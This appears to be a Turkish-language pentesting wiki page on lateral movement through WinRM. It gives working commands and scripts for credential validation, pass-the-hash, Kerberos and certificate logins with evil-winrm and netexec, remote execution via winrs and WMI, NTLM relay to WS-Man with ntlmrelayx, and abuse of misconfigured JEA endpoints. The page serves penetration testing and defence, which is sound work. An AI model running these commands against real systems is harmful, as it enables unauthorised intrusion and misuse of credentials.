# WinRM

{{#include ../../banners/hacktricks-training.md}}

WinRM, Windows ortamlarında en kullanışlı **yatay hareket** yöntemlerinden biridir; çünkü SMB hizmeti oluşturma hilelerine gerek kalmadan **WS-Man/HTTP(S)** üzerinden uzak bir kabuk sunar. Hedefte **5985/5986** açıksa ve hesabınızın uzaktan bağlantı kurma izni varsa, çoğu zaman "geçerli kimlik bilgileri"nden "etkileşimli kabuk"a çok hızlı geçebilirsiniz.

**Protokol/hizmet numaralandırması**, dinleyiciler, WinRM'yi etkinleştirme, `Invoke-Command` ve genel istemci kullanımı için şuraya bakın:

{{#ref}}
../../network-services-pentesting/5985-5986-pentesting-winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="why-operators-like-winrm"></span>Operatörler WinRM'yi neden tercih ediyor?

- SMB/RPC yerine **HTTP/HTTPS** kullanır; bu nedenle PsExec tarzı yürütmenin engellendiği yerlerde bile çoğunlukla çalışır.
- **Kerberos** ile hedefe yeniden kullanılabilir kimlik bilgileri gönderilmez.
- **Windows**, **Linux** ve **Python** araçlarıyla sorunsuz çalışır (`winrs`, `evil-winrm`, `pypsrp`, `netexec`).
- Etkileşimli PowerShell uzaktan bağlantısı, hedefte kimliği doğrulanmış kullanıcının bağlamında **`wsmprovhost.exe`** işlemini başlatır; bu, hizmet tabanlı yürütmeden operasyonel olarak farklıdır.

## <span class="translation-source-anchor" id="access-model-and-prerequisites"></span>Erişim modeli ve ön koşullar

Uygulamada, WinRM ile başarılı yatay hareket **üç** şeye bağlıdır:

1. Hedefte bir **WinRM dinleyicisi** (`5985`/`5986`) ve erişime izin veren güvenlik duvarı kuralları bulunmalıdır.
2. Hesap, uç noktada **kimlik doğrulaması** yapabilmelidir.
3. Hesabın **uzaktan bağlantı oturumu açma** izni olmalıdır.

Bu erişimi elde etmenin yaygın yolları:

- Hedefte **Yerel Yönetici** olmak.
- Daha yeni sistemlerde **Uzaktan Yönetim Kullanıcıları** grubuna veya bu grubu hâlâ tanıyan sistemlerde/bileşenlerde **WinRMRemoteWMIUsers__** grubuna üye olmak.
- Yerel güvenlik tanımlayıcıları / PowerShell uzaktan bağlantı ACL değişiklikleri aracılığıyla açıkça devredilmiş uzaktan bağlantı hakları.

Yönetici haklarıyla bir bilgisayarı zaten kontrol ediyorsanız, burada açıklanan teknikleri kullanarak **tam yönetici grubu üyeliği olmadan da WinRM erişimi devredebileceğinizi** unutmayın:

{{#ref}}
../active-directory-methodology/security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="authentication-gotchas-that-matter-during-lateral-movement"></span>Yatay hareket sırasında önem taşıyan kimlik doğrulama ayrıntıları

- **Kerberos, ana bilgisayar adı/FQDN gerektirir**. IP adresiyle bağlanırsanız istemci genellikle **NTLM/Negotiate** yöntemine geri döner.
- **Çalışma grubu** veya güven sınırlarını aşan özel durumlarda NTLM genellikle ya **HTTPS** kullanılmasını ya da hedefin istemcideki **TrustedHosts** listesine eklenmesini gerektirir.
- Çalışma grubunda Negotiate üzerinden **yerel hesaplarla** bağlanırken, yerleşik Yönetici hesabı kullanılmadıkça veya `LocalAccountTokenFilterPolicy=1` ayarlanmadıkça UAC'nin uzaktan erişim kısıtlamaları erişimi engelleyebilir.
- PowerShell uzaktan bağlantısı varsayılan olarak **`HTTP/<host>` SPN**'ini kullanır. `HTTP/<host>` zaten başka bir hizmet hesabına kayıtlıysa WinRM Kerberos `0x80090322` hatası verebilir; bağlantı noktası belirtilmiş bir SPN kullanın veya söz konusu SPN mevcutsa **`WSMAN/<host>`** değerine geçin.<sup>[[3]](#references)</sup>

Parola püskürtme sırasında geçerli kimlik bilgileri elde ederseniz, bunların bir kabuk erişimi sağlayıp sağlamadığını kontrol etmenin en hızlı yolu genellikle WinRM üzerinden doğrulamaktır:

{{#ref}}
../active-directory-methodology/password-spraying.md
{{#endref}}

## <span class="translation-source-anchor" id="linux-to-windows-lateral-movement"></span>Linux'tan Windows'a yanal hareket

### <span class="translation-source-anchor" id="netexec--crackmapexec-for-validation-and-one-shot-execution"></span>Doğrulama ve tek seferlik çalıştırma için NetExec / CrackMapExec

```bash
# Validate creds and execute a simple command
netexec winrm <HOST_FQDN> -u <USER> -p '<PASSWORD>' -x "whoami /all"

# Pass-the-Hash
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -x "hostname"

# PowerShell command instead of cmd.exe
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -X '$PSVersionTable'
```

### <span class="translation-source-anchor" id="evil-winrm-for-interactive-shells"></span>Etkileşimli kabuklar için Evil-WinRM

`evil-winrm`, **parolaları**, **NT karmalarını**, **Kerberos biletlerini**, **istemci sertifikalarını**, dosya aktarımını ve belleğe yüklenen PowerShell/.NET'i desteklediğinden Linux'tan kullanılabilecek en elverişli etkileşimli seçenek olmaya devam ediyor.

```bash
# Password
evil-winrm -i <HOST_FQDN> -u <USER> -p '<PASSWORD>'

# Pass-the-Hash
evil-winrm -i <HOST_FQDN> -u <USER> -H <NTHASH>

# Kerberos using an existing ccache/kirbi
export KRB5CCNAME=./user.ccache
evil-winrm -i <HOST_FQDN> -r <REALM.LOCAL>
```

### <span class="translation-source-anchor" id="kerberos-spn-edge-case-http-vs-wsman"></span>Kerberos SPN uç durumu: `HTTP` yerine `WSMAN`

Varsayılan **`HTTP/<host>`** SPN'si Kerberos hatalarına neden olduğunda, bunun yerine **`WSMAN/<host>`** bileti istemeyi/kullanmayı deneyin. Bu durum, `HTTP/<host>` öğesinin zaten başka bir hizmet hesabına bağlı olduğu sıkılaştırılmış veya sıra dışı kurumsal kurulumlarda görülür.<sup>[[3]](#references)</sup>

```bash
# Example: use a WSMAN ticket instead of the default HTTP SPN
export KRB5CCNAME=administrator@WSMAN_srv01.domain.local@DOMAIN.LOCAL.ccache
evil-winrm -i srv01.domain.local -r DOMAIN.LOCAL --spn WSMAN
```

Bu, genel bir `HTTP` bileti yerine özellikle bir **WSMAN** hizmet bileti sahteciliği yaptığınızda veya istediğiniz **RBCD / S4U** kötüye kullanımından sonra da işe yarar.

### <span class="translation-source-anchor" id="certificate-based-authentication"></span>Sertifika tabanlı kimlik doğrulama

WinRM ayrıca **istemci sertifikasıyla kimlik doğrulamayı** destekler; ancak sertifika hedefte bir **yerel hesaba** eşlenmiş olmalıdır. Saldırgan açısından bu, şu durumlarda önem taşır:

- WinRM için önceden eşlenmiş geçerli bir istemci sertifikasını ve özel anahtarını çaldınız/dışa aktardınız;
- bir sorumlu için sertifika elde etmek ve ardından başka bir kimlik doğrulama yoluna geçmek amacıyla **AD CS / Sertifikayla Geçiş** yöntemini kötüye kullandınız;
- parola tabanlı uzaktan erişimden özellikle kaçınan ortamlarda çalışıyorsunuz.

```bash
evil-winrm -i <HOST_FQDN> -S -c user.crt -k user.key
```

İstemci sertifikalı WinRM, parola/karmayla/Kerberos kimlik doğrulamasına kıyasla çok daha seyrek kullanılır; ancak mevcut olduğunda parola değişiminden sonra da geçerliliğini koruyan **parolasız yanal hareket** yolu sağlayabilir.

### <span class="translation-source-anchor" id="python--automation-with-pypsrp"></span>`pypsrp` ile Python / otomasyon

Operatör kabuğu yerine otomasyona ihtiyacınız varsa, `pypsrp` Python'dan WinRM/PSRP kullanmanızı sağlar ve **NTLM**, **sertifika kimlik doğrulaması**, **Kerberos** ve **CredSSP** desteği sunar.<sup>[[2]](#references)</sup>

```python
from pypsrp.client import Client

client = Client(
    "srv01.domain.local",
    username="DOMAIN\\user",
    password="Password123!",
    ssl=False,
)
stdout, stderr, rc = client.execute_cmd("whoami /all")
print(stdout, stderr, rc)
```


Üst düzey `Client` sarmalayıcısından daha ayrıntılı denetime ihtiyacınız varsa, alt düzey `WSMan` + `RunspacePool` API'leri operatörlerin sık karşılaştığı iki sorun için kullanışlıdır:

- birçok PowerShell istemcisinin kullandığı varsayılan `HTTP` beklentisi yerine Kerberos hizmeti/SPN olarak **`WSMAN`** kullanmaya zorlamak;
- `Microsoft.PowerShell` yerine **varsayılan olmayan bir PSRP uç noktasına** , örneğin **JEA** / özel oturum yapılandırmasına bağlanmak.

```python
from pypsrp.wsman import WSMan
from pypsrp.powershell import PowerShell, RunspacePool

wsman = WSMan(
    "srv01.domain.local",
    auth="kerberos",
    ssl=False,
    negotiate_service="WSMAN",
)

with wsman, RunspacePool(wsman, configuration_name="MyJEAEndpoint") as pool, PowerShell(pool) as ps:
    ps.add_script("whoami; Get-Command")
    output = ps.invoke()
    print(output)
```

### <span class="translation-source-anchor" id="custom-psrp-endpoints-and-jea-matter-during-lateral-movement"></span>Özel PSRP uç noktaları ve JEA, yanal hareket sırasında önem taşır

WinRM kimlik doğrulamasının başarılı olması, her zaman kısıtlamasız varsayılan `Microsoft.PowerShell` uç noktasına erişeceğiniz anlamına **gelmez** . Olgun ortamlarda kendi ACL'leri ve çalıştırma davranışları olan **özel oturum yapılandırmaları** veya **JEA** uç noktaları bulunabilir.<sup>[[1]](#references)</sup>

Bir Windows ana bilgisayarında zaten kod çalıştırabiliyorsanız ve hangi uzaktan erişim yüzeylerinin mevcut olduğunu anlamak istiyorsanız, kayıtlı uç noktaları listeleyin:

```powershell
Get-PSSessionConfiguration | Select-Object Name, Permission
```

Kullanışlı bir uç nokta mevcutsa varsayılan kabuk yerine onu açıkça hedefleyin:

```powershell
Enter-PSSession -ComputerName srv01.domain.local -ConfigurationName MyJEAEndpoint
```

Saldırı açısından pratik sonuçlar:

- **Kısıtlanmış** bir uç nokta; hizmet denetimi, dosya erişimi, işlem oluşturma veya keyfî .NET / harici komut yürütme için doğru cmdlet’leri/işlevleri sunuyorsa yanal hareket için yine de yeterli olabilir.
- **Yanlış yapılandırılmış bir JEA** rolü, `Start-Process` gibi tehlikeli komutları, geniş joker karakterleri, yazılabilir sağlayıcıları veya amaçlanan kısıtlamaları aşmanızı sağlayan özel proxy işlevlerini sunduğunda özellikle değerlidir.
- **RunAs sanal hesapları** veya **gMSA’ler** tarafından desteklenen uç noktalar, çalıştırdığınız komutların etkin güvenlik bağlamını değiştirir. Özellikle gMSA destekli bir uç nokta, normal bir WinRM oturumu klasik yetkilendirme sorununa takılsa bile **ikinci atlamada ağ kimliği** sağlayabilir.

Özel bir kısıtlı uç nokta için, etkin komut izinlerini ve betik izinlerini ayrı ayrı inceleyin: kısa bir `Get-Command` listesi, mevcut bir `.ps1` dosyasının çalıştırılamayacağını tek başına kanıtlamaz. [JEA rolü yetenekleri](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities), hangi betik yollarının çağrılabileceğini açıkça denetler; diğer özel uç noktalar farklı oturum kuralları uygulayabilir. İzin verilen bir betik, başka bir ana bilgisayar için kimlik bilgisi oluşturmak üzere depolanmış bir `SecureString` kullanıyorsa, açık bir anahtar olmadan oluşturulan bir blob, [Windows DPAPI](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) kullanır ve şifresini çözmek için genellikle korumayı sağlayan kullanıcının ve makinenin bağlamını gerektirir. Yazılabilir kaynak kodu veya kopyalanmış bir blob’u ana bilgisayarlar arası bir ayrıcalık yükseltme yolu olarak değerlendirmeden önce betiğin ACL’sini, izin verilen çağrılma biçimini, çalıştırma kimliğini ve sonraki aşamalardaki kimlik bilgisi haklarını inceleyin. Pasif numaralandırma sırasında korunan değeri yazdırmayın.

Dosya yolu kabul eden özel bir JEA işlevi için kayıtlı uç noktanın ACL’sini, eşlenmiş rol yeteneğini ve etkin çalıştırma kimliğini birlikte inceleyin. Çağıran taraf `NoLanguage` modundayken işlev gövdesi sistemin varsayılan dil modunda çalışabilir; sanal bir hesabın yerel yönetici hakları da olabilir. İşlev izin verilen bir dizini ham bir dize önekiyle denetliyor ve ardından sağlanan yolu okuyorsa, `..` bileşenleri bu dizinin dışına çözümlenebilir. Sınır; çağıranın dil modu veya görünürdeki önek değil, işlevin kimliği altında çözümlenen yoldur. Okunabilir bir `.psrc` veya `.pssc` dosyasını ayrıcalıklı dosya okuma bulgusu olarak değerlendirmeden önce erişilebilir işlevi ve son yol doğrulamasını teyit edin. Microsoft’un [JEA rol yeteneği](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities) ve [güvenlik konuları](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations) yönergelerine bakın.

## <span class="translation-source-anchor" id="windows-native-winrm-lateral-movement"></span>Windows yerel WinRM ile yanal hareket

### `winrs.exe`

`winrs.exe` yerleşik bir araçtır ve etkileşimli bir PowerShell uzaktan yönetim oturumu açmadan **yerel WinRM komut yürütmesi** istediğinizde kullanışlıdır:

```cmd
winrs -r:srv01.domain.local cmd /c whoami
winrs -r:https://srv01.domain.local:5986 -u:DOMAIN\\user -p:Password123! hostname
```

Pratikte unutulması kolay ve önemli iki bayrak vardır:

- Uzak asıl kullanıcı **yerel yönetici değilse** genellikle `/noprofile` gerekir.
- `/allowdelegate`, uzak kabuğun kimlik bilgilerinizi **üçüncü bir ana bilgisayara** karşı kullanmasını sağlar (örneğin, komutun `\\fileserver\share` yoluna erişmesi gerektiğinde).

```cmd
winrs -r:srv01.domain.local /noprofile cmd /c set
winrs -r:srv01.domain.local /allowdelegate cmd /c dir \\fileserver.domain.local\share
```

Operasyonel açıdan `winrs.exe` genellikle aşağıdakine benzer bir uzak işlem zinciri oluşturur:

```text
svchost.exe (DcomLaunch) -> winrshost.exe -> cmd.exe /c <command>
```

Bunu akılda tutmakta fayda var; çünkü hizmet tabanlı yürütmeden ve etkileşimli PSRP oturumlarından farklıdır.

### <span class="translation-source-anchor" id="winrmcmd--ws-man-com-instead-of-powershell-remoting"></span>PowerShell uzaktan yönetimi yerine `winrm.cmd` / WS-Man COM

Ayrıca `Enter-PSSession` kullanmadan, WS-Man üzerinden WMI sınıflarını çağırarak **WinRM aktarımı** aracılığıyla da komut yürütebilirsiniz. Böylece aktarım WinRM olarak kalırken uzak yürütme ilkeli **WMI `Win32_Process.Create`** olur:

```cmd
winrm invoke Create wmicimv2/Win32_Process @{CommandLine="cmd.exe /c whoami > C:\\Windows\\Temp\\who.txt"} -r:srv01.domain.local
```

Bu yaklaşım şu durumlarda kullanışlıdır:

- PowerShell günlükleri yakından izleniyorsa.
- Klasik bir PS uzaktan yönetim iş akışı olmadan **WinRM aktarımını** kullanmak istiyorsanız.
- **`WSMan.Automation`** COM nesnesi etrafında özel araçlar geliştiriyor veya kullanıyorsanız.

## <span class="translation-source-anchor" id="ntlm-relay-to-winrm-ws-man"></span>WinRM'e (WS-Man) NTLM aktarımı

SMB aktarımı imzalama nedeniyle engellendiğinde ve LDAP aktarımı kısıtlandığında, **WS-Man/WinRM** hâlâ cazip bir aktarım hedefi olabilir. Modern `ntlmrelayx.py`, **WinRM aktarım sunucuları** içerir ve **`wsman://`** veya **`winrms://`** hedeflerine aktarım yapabilir.

```bash
# Relay to HTTP WinRM
ntlmrelayx.py -t wsman://srv01.domain.local --no-smb-server -smb2support

# Relay to HTTPS WinRM
ntlmrelayx.py -t winrms://srv01.domain.local --no-smb-server -smb2support
```

Uygulamaya yönelik iki not:

- Aktarım, hedef **NTLM** 'i kabul ettiğinde ve aktarılan asıl kullanıcı WinRM kullanma yetkisine sahip olduğunda en kullanışlıdır.
- Impacket'in güncel kodu, **`WSMANIDENTIFY: unauthenticated`** isteklerini özellikle işler; böylece `Test-WSMan` tarzı yoklamalar aktarım akışını bozmaz.

İlk WinRM oturumunu açtıktan sonraki çoklu atlama kısıtlamaları için şunlara bakın:

{{#ref}}
../active-directory-methodology/kerberos-double-hop-problem.md
{{#endref}}

## <span class="translation-source-anchor" id="opsec-and-detection-notes"></span>OPSEC ve tespit notları

- **Etkileşimli PowerShell uzaktan yönetimi** genellikle hedefte **`wsmprovhost.exe`** oluşturur.
- **`winrs.exe`** genellikle **`winrshost.exe`** dosyasını ve ardından istenen alt süreci oluşturur.
- Özel **JEA** uç noktaları, işlemleri **`WinRM_VA_*`** sanal hesapları veya yapılandırılmış bir **gMSA** olarak yürütebilir; bu da telemetriyi ve ikinci atlama davranışını normal bir kullanıcı bağlamındaki kabuğa kıyasla değiştirir.<sup>[[1]](#references)</sup>
- Ham `cmd.exe` yerine PSRP kullanıyorsanız **ağ oturumu açma** telemetrisi, WinRM hizmeti olayları ve PowerShell operasyonel/komut bloğu günlüklerinin oluşmasını bekleyin.
- Yalnızca tek bir komuta ihtiyacınız varsa, `winrs.exe` veya tek seferlik WinRM yürütmesi, uzun süreli etkileşimli bir uzaktan yönetim oturumundan daha az dikkat çekebilir.
- Kerberos kullanılabiliyorsa, hem güven sorunlarını hem de istemci tarafında `TrustedHosts` üzerinde yapılması gereken uygunsuz değişiklikleri azaltmak için IP + NTLM yerine **FQDN + Kerberos** kullanmayı tercih edin.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Microsoft: JEA Güvenlik Konuları](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations?view=powershell-7.6)
- [2] [pypsrp README](https://github.com/jborean93/pypsrp)
- [3] [Microsoft: PowerShell'i WinRM aracılığıyla uzak sunucuya bağlarken `0x80090322` hatası](https://learn.microsoft.com/en-us/troubleshoot/windows-server/system-management-components/error-0x80090322-when-connecting-powershell-to-remote-server-via-winrm)


{{#include ../../banners/hacktricks-training.md}}
